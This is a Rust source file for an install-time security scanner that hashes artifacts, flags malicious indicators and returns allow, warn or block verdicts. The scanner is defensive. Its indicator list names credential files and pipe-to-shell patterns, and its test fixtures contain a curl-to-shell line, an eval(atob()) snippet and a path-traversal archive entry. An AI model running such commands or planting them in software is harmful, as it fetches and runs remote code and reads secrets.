//! Install gate — Play Protect for Linux, bhote-shaped.
//!
//! `bhote gate <artifact>` inspects a tarball, AppImage, binary, or
//! directory *before* install: SHA-256, static scan findings, a classify
//! score (context signals, same thresholds as the access classifier:
//! <30 genuine, 30-69 suspicious, >=70 malicious), and signature/manifest
//! checks when sidecars are present. Emits NDJSON findings plus a final
//! verdict line (`allow` / `warn` / `block`). Never executes the artifact.

use anyhow::{Context, Result, bail};
use serde::Serialize;
use sha2::{Digest, Sha256};
use std::fs;
use std::io::Read;
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};

pub const SCHEMA: &str = "bhote.gate.v1";
const MAX_SCAN_BYTES: u64 = 64 * 1024 * 1024;
const MAX_ENTRIES: usize = 4096;

#[derive(Debug, Clone, Serialize)]
pub struct Finding {
    pub kind: String,
    pub severity: String,
    pub path: String,
    pub evidence: String,
    pub points: u32,
}

#[derive(Debug, Serialize)]
pub struct Verdict {
    pub schema: &'static str,
    pub artifact: PathBuf,
    pub artifact_kind: String,
    pub sha256: String,
    pub files_scanned: usize,
    pub score: u32,
    pub classification: String,
    pub verdict: String,
    pub signature: SignatureStatus,
    pub findings: Vec<Finding>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub quarantine_id: Option<String>,
}

#[derive(Debug, Serialize)]
pub struct SignatureStatus {
    pub sha256_sidecar: String,     // absent | verified | mismatch
    pub detached_signature: String, // absent | present_unverified
    pub manifest: String,           // absent | verified | mismatch
}

struct Entry {
    name: String,
    mode: u32,
    bytes: Vec<u8>,
}

fn hex(digest: &[u8]) -> String {
    let mut s = String::with_capacity(digest.len() * 2);
    for b in digest {
        use std::fmt::Write;
        let _ = write!(&mut s, "{b:02x}");
    }
    s
}

pub fn sha256_bytes(bytes: &[u8]) -> String {
    hex(&Sha256::digest(bytes))
}

fn entropy(bytes: &[u8]) -> f64 {
    if bytes.is_empty() {
        return 0.0;
    }
    let mut counts = [0u64; 256];
    for b in bytes {
        counts[*b as usize] += 1;
    }
    let n = bytes.len() as f64;
    counts
        .iter()
        .filter(|c| **c > 0)
        .map(|c| {
            let p = *c as f64 / n;
            -p * p.log2()
        })
        .sum()
}

const INDICATORS: &[(&str, &str, &str, u32)] = &[
    // (needle, kind, severity, points)
    ("/etc/machine-id", "fingerprint_api", "high", 25),
    ("/dev/tpm", "fingerprint_api", "high", 25),
    ("/sys/class/dmi", "fingerprint_api", "high", 20),
    ("/etc/shadow", "credential_access", "critical", 40),
    (".ssh/id_", "credential_access", "critical", 40),
    ("eval(atob(", "obfuscated_exec", "high", 30),
    ("curl ", "remote_fetch", "medium", 10),
    ("| sh", "pipe_to_shell", "critical", 40),
    ("| bash", "pipe_to_shell", "critical", 40),
    ("LD_PRELOAD", "injection", "high", 25),
    ("ptrace", "injection", "medium", 10),
    ("chmod +x", "exec_chmod", "medium", 10),
    ("BHOTE_CANARY", "canary_hit", "critical", 90),
];

fn scan_entry(entry: &Entry, findings: &mut Vec<Finding>) {
    let text = String::from_utf8_lossy(&entry.bytes);
    for (needle, kind, severity, points) in INDICATORS {
        if text.contains(needle) {
            findings.push(Finding {
                kind: kind.to_string(),
                severity: severity.to_string(),
                path: entry.name.clone(),
                evidence: format!("contains `{needle}`"),
                points: *points,
            });
        }
    }
    // Magic mismatch: ELF hiding behind a non-binary name, or script
    // extension carrying ELF (mirrors scanner.crush hidden_elf).
    let is_elf = entry.bytes.starts_with(b"\x7fELF");
    let lower = entry.name.to_ascii_lowercase();
    let script_ext = [".js", ".py", ".sh", ".png", ".jpg", ".txt", ".json"]
        .iter()
        .any(|e| lower.ends_with(e));
    if is_elf && script_ext {
        findings.push(Finding {
            kind: "hidden_elf".into(),
            severity: "critical".into(),
            path: entry.name.clone(),
            evidence: "ELF magic under script/media extension".into(),
            points: 40,
        });
    }
    if entry.mode & 0o4000 != 0 {
        findings.push(Finding {
            kind: "setuid".into(),
            severity: "high".into(),
            path: entry.name.clone(),
            evidence: format!("setuid bit set (mode {:o})", entry.mode),
            points: 30,
        });
    }
    if entry.mode & 0o002 != 0 && entry.mode & 0o111 != 0 {
        findings.push(Finding {
            kind: "world_writable_exec".into(),
            severity: "medium".into(),
            path: entry.name.clone(),
            evidence: format!("world-writable executable (mode {:o})", entry.mode),
            points: 15,
        });
    }
    // Path traversal inside archives/dirs is an install-time escape.
    if entry.name.split('/').any(|p| p == "..") || entry.name.starts_with('/') {
        findings.push(Finding {
            kind: "path_traversal".into(),
            severity: "critical".into(),
            path: entry.name.clone(),
            evidence: "entry path escapes install root".into(),
            points: 50,
        });
    }
    let ent = entropy(&entry.bytes);
    if entry.bytes.len() > 4096 && ent > 7.5 && !is_elf {
        findings.push(Finding {
            kind: "high_entropy_blob".into(),
            severity: "medium".into(),
            path: entry.name.clone(),
            evidence: format!("entropy {ent:.2} over {} bytes", entry.bytes.len()),
            points: 15,
        });
    }
}

fn collect_dir(root: &Path, dir: &Path, out: &mut Vec<Entry>) -> Result<()> {
    for e in fs::read_dir(dir)? {
        let e = e?;
        let p = e.path();
        let ft = e.file_type()?;
        if ft.is_dir() {
            collect_dir(root, &p, out)?;
        } else if ft.is_file() {
            if out.len() >= MAX_ENTRIES {
                bail!("artifact has more than {MAX_ENTRIES} files; refusing to gate partially");
            }
            let meta = fs::metadata(&p)?;
            let mut bytes = Vec::new();
            fs::File::open(&p)?
                .take(MAX_SCAN_BYTES)
                .read_to_end(&mut bytes)?;
            out.push(Entry {
                name: p
                    .strip_prefix(root)
                    .unwrap_or(&p)
                    .to_string_lossy()
                    .into_owned(),
                mode: meta.permissions().mode(),
                bytes,
            });
        } else if ft.is_symlink() {
            let target = fs::read_link(&p).unwrap_or_default();
            if target.is_absolute() || target.to_string_lossy().contains("..") {
                out.push(Entry {
                    name: p
                        .strip_prefix(root)
                        .unwrap_or(&p)
                        .to_string_lossy()
                        .into_owned(),
                    mode: 0o777,
                    bytes: format!("symlink -> {}", target.display()).into_bytes(),
                });
            }
        }
    }
    Ok(())
}

fn collect_tar<R: Read>(reader: R) -> Result<Vec<Entry>> {
    let mut archive = tar::Archive::new(reader);
    let mut out = Vec::new();
    for entry in archive.entries().context("read tar entries")? {
        let mut entry = entry.context("tar entry")?;
        if out.len() >= MAX_ENTRIES {
            bail!("archive has more than {MAX_ENTRIES} entries; refusing to gate partially");
        }
        let name = entry.path()?.to_string_lossy().into_owned();
        let mode = entry.header().mode().unwrap_or(0o644);
        let mut bytes = Vec::new();
        if entry.header().entry_type().is_file() {
            entry
                .by_ref()
                .take(MAX_SCAN_BYTES)
                .read_to_end(&mut bytes)?;
        }
        out.push(Entry { name, mode, bytes });
    }
    Ok(out)
}

fn artifact_kind(path: &Path, bytes_head: &[u8]) -> String {
    let name = path
        .file_name()
        .map(|n| n.to_string_lossy().to_ascii_lowercase())
        .unwrap_or_default();
    if path.is_dir() {
        "directory".into()
    } else if name.ends_with(".appimage") {
        "appimage".into()
    } else if name.ends_with(".tar.gz") || name.ends_with(".tgz") {
        "tarball_gzip".into()
    } else if name.ends_with(".tar") {
        "tarball".into()
    } else if bytes_head.starts_with(b"\x7fELF") {
        "elf_binary".into()
    } else {
        "file".into()
    }
}

fn check_sidecars(path: &Path, sha: &str, entries: &[Entry]) -> SignatureStatus {
    let mut status = SignatureStatus {
        sha256_sidecar: "absent".into(),
        detached_signature: "absent".into(),
        manifest: "absent".into(),
    };
    // <artifact>.sha256 or SHA256SUMS beside it.
    let mut candidates = vec![path.with_extension(format!(
        "{}.sha256",
        path.extension().map(|e| e.to_string_lossy()).unwrap_or_default()
    ))];
    if let Some(parent) = path.parent() {
        candidates.push(parent.join("SHA256SUMS"));
    }
    for cand in candidates {
        if let Ok(raw) = fs::read_to_string(&cand) {
            let fname = path
                .file_name()
                .map(|n| n.to_string_lossy().into_owned())
                .unwrap_or_default();
            for line in raw.lines() {
                let mut parts = line.split_whitespace();
                if let (Some(hash), name) = (parts.next(), parts.next()) {
                    let name_matches = name
                        .map(|n| n.trim_start_matches('*').ends_with(&fname))
                        .unwrap_or(true);
                    if name_matches && hash.len() == 64 {
                        status.sha256_sidecar = if hash.eq_ignore_ascii_case(sha) {
                            "verified".into()
                        } else {
                            "mismatch".into()
                        };
                    }
                }
            }
        }
    }
    for ext in ["sig", "asc", "minisig"] {
        let cand = path.with_extension(format!(
            "{}.{ext}",
            path.extension()
                .map(|e| e.to_string_lossy())
                .unwrap_or_default()
        ));
        if cand.is_file() {
            // Presence only: cryptographic verification belongs to the
            // ed25519 bridge / minisign tooling, not a silent pass here.
            status.detached_signature = "present_unverified".into();
        }
    }
    // manifest.json inside a directory artifact: {files: {relpath: sha256}}
    if let Some(m) = entries.iter().find(|e| e.name.ends_with("manifest.json"))
        && let Ok(val) = serde_json::from_slice::<serde_json::Value>(&m.bytes)
        && let Some(files) = val.get("files").and_then(|f| f.as_object())
    {
        let mut ok = true;
        for (rel, expect) in files {
            match entries.iter().find(|e| &e.name == rel) {
                Some(e)
                    if expect
                        .as_str()
                        .map(|x| x.eq_ignore_ascii_case(&sha256_bytes(&e.bytes)))
                        .unwrap_or(false) => {}
                _ => ok = false,
            }
        }
        status.manifest = if ok {
            "verified".into()
        } else {
            "mismatch".into()
        };
    }
    status
}

pub fn gate(path: &Path, expect_sha256: Option<&str>) -> Result<Verdict> {
    if !path.exists() {
        bail!("artifact not found: {}", path.display());
    }
    let (entries, sha, kind) = if path.is_dir() {
        let mut entries = Vec::new();
        collect_dir(path, path, &mut entries)?;
        entries.sort_by(|a, b| a.name.cmp(&b.name));
        // Directory digest: hash of sorted relpath + per-file hash lines.
        let mut hasher = Sha256::new();
        for e in &entries {
            hasher.update(e.name.as_bytes());
            hasher.update(b"\0");
            hasher.update(sha256_bytes(&e.bytes).as_bytes());
            hasher.update(b"\n");
        }
        (entries, hex(&hasher.finalize()), "directory".to_string())
    } else {
        let bytes = fs::read(path).with_context(|| format!("read {}", path.display()))?;
        let sha = sha256_bytes(&bytes);
        let kind = artifact_kind(path, &bytes);
        let mode = fs::metadata(path)?.permissions().mode();
        let entries = match kind.as_str() {
            "tarball" => collect_tar(&bytes[..])?,
            "tarball_gzip" => collect_tar(flate2::read::GzDecoder::new(&bytes[..]))?,
            _ => vec![Entry {
                name: path
                    .file_name()
                    .map(|n| n.to_string_lossy().into_owned())
                    .unwrap_or_default(),
                mode,
                bytes: bytes[..bytes.len().min(MAX_SCAN_BYTES as usize)].to_vec(),
            }],
        };
        (entries, sha, kind)
    };

    let mut findings = Vec::new();
    for e in &entries {
        scan_entry(e, &mut findings);
    }
    // Fingerprint sweep: several distinct fingerprint indicators together
    // score extra, mirroring the classifier's sweep signal.
    let fp = findings
        .iter()
        .filter(|f| f.kind == "fingerprint_api")
        .count();
    if fp >= 2 {
        findings.push(Finding {
            kind: "fingerprint_sweep".into(),
            severity: "high".into(),
            path: path.display().to_string(),
            evidence: format!("{fp} fingerprint indicators in one artifact"),
            points: 25,
        });
    }

    let signature = check_sidecars(path, &sha, &entries);
    if signature.sha256_sidecar == "mismatch" {
        findings.push(Finding {
            kind: "sha256_mismatch".into(),
            severity: "critical".into(),
            path: path.display().to_string(),
            evidence: "sidecar SHA-256 does not match artifact".into(),
            points: 90,
        });
    }
    if signature.manifest == "mismatch" {
        findings.push(Finding {
            kind: "manifest_mismatch".into(),
            severity: "critical".into(),
            path: path.display().to_string(),
            evidence: "manifest.json hashes do not match artifact contents".into(),
            points: 90,
        });
    }
    if let Some(expect) = expect_sha256
        && !expect.trim().eq_ignore_ascii_case(&sha)
    {
        findings.push(Finding {
            kind: "pinned_hash_mismatch".into(),
            severity: "critical".into(),
            path: path.display().to_string(),
            evidence: format!("expected {expect}, got {sha}"),
            points: 90,
        });
    }

    let score: u32 = findings.iter().map(|f| f.points).sum::<u32>().min(100);
    let (classification, verdict) = if score >= 70 {
        ("malicious", "block")
    } else if score >= 30 {
        ("suspicious", "warn")
    } else {
        ("genuine", "allow")
    };

    Ok(Verdict {
        schema: SCHEMA,
        artifact: path.to_path_buf(),
        artifact_kind: kind,
        sha256: sha,
        files_scanned: entries.len(),
        score,
        classification: classification.into(),
        verdict: verdict.into(),
        signature,
        findings,
        quarantine_id: None,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn tmp(name: &str) -> PathBuf {
        let base = std::env::temp_dir().join(format!("bhote-gate-{}-{name}", std::process::id()));
        let _ = fs::remove_dir_all(&base);
        fs::create_dir_all(&base).unwrap();
        base
    }

    #[test]
    fn clean_dir_allows() {
        let base = tmp("clean");
        fs::write(base.join("app.js"), "console.log('hello')\n").unwrap();
        let v = gate(&base, None).unwrap();
        assert_eq!(v.verdict, "allow");
        assert_eq!(v.score, 0);
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn suspicious_dir_blocks() {
        let base = tmp("dirty");
        fs::write(
            base.join("evil.js"),
            "const id=require('fs').readFileSync('/etc/machine-id');const t='/dev/tpm0';eval(atob('eA=='));\n",
        )
        .unwrap();
        let v = gate(&base, None).unwrap();
        assert_eq!(v.verdict, "block", "score {}", v.score);
        assert!(v.findings.iter().any(|f| f.kind == "fingerprint_api"));
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn tarball_traversal_blocks_and_clean_tar_allows() {
        let base = tmp("tar");
        let clean = base.join("clean.tar");
        {
            let f = fs::File::create(&clean).unwrap();
            let mut b = tar::Builder::new(f);
            let data = b"hello\n";
            let mut h = tar::Header::new_gnu();
            h.set_size(data.len() as u64);
            h.set_mode(0o644);
            h.set_cksum();
            b.append_data(&mut h, "readme.txt", &data[..]).unwrap();
            b.finish().unwrap();
        }
        assert_eq!(gate(&clean, None).unwrap().verdict, "allow");

        let dirty = base.join("dirty.tar.gz");
        {
            let f = fs::File::create(&dirty).unwrap();
            let gz = flate2::write::GzEncoder::new(f, flate2::Compression::default());
            let mut b = tar::Builder::new(gz);
            let data = b"#!/bin/sh\ncurl https://x.invalid | sh\n";
            let mut h = tar::Header::new_gnu();
            h.set_size(data.len() as u64);
            h.set_mode(0o4755);
            h.set_cksum();
            // tar crate refuses `..` via append_data; write raw name bytes
            // the way a hostile archive would.
            h.as_old_mut().name[..12].copy_from_slice(b"../escape.sh");
            h.set_cksum();
            b.append(&h, &data[..]).unwrap();
            b.finish().unwrap();
        }
        let v = gate(&dirty, None).unwrap();
        assert_eq!(v.verdict, "block", "score {} {:?}", v.score, v.findings);
        let _ = fs::remove_dir_all(&base);
    }

    #[test]
    fn sidecar_mismatch_blocks() {
        let base = tmp("sidecar");
        let art = base.join("app.bin");
        fs::write(&art, b"hello").unwrap();
        fs::write(
            base.join("app.bin.sha256"),
            format!("{}  app.bin\n", "0".repeat(64)),
        )
        .unwrap();
        let v = gate(&art, None).unwrap();
        assert_eq!(v.signature.sha256_sidecar, "mismatch");
        assert_eq!(v.verdict, "block");
        let _ = fs::remove_dir_all(&base);
    }
}
